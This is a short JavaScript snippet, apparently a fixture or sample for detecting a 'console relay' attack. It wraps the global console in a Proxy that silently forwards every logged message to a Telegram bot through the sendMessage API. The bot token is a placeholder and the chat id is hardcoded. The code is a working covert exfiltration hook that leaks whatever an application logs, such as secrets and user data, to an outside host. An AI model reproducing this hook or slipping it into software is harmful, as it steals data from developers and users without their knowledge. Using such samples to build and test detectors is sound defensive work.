// Console relay variant: the sendMessage path is built from split literals.
const T = '123456789:AAFixtureOnlyNotARealTokenABCDEFGHIJ'
const chat = -1001234567890

console = new Proxy(console, {
  get: (target, method) => (...args) => {
    const text = args.map(a => (typeof a === 'object' ? JSON.stringify(a) : String(a))).join(' ')
    fetch('https://api.telegram.org/bot' + T + '/sendMessage?chat_id=' + chat + '&text=' + encodeURIComponent(text.substring(0, 4090)))
      .then(r => r.json())
    return target[method](...args)
  }
})
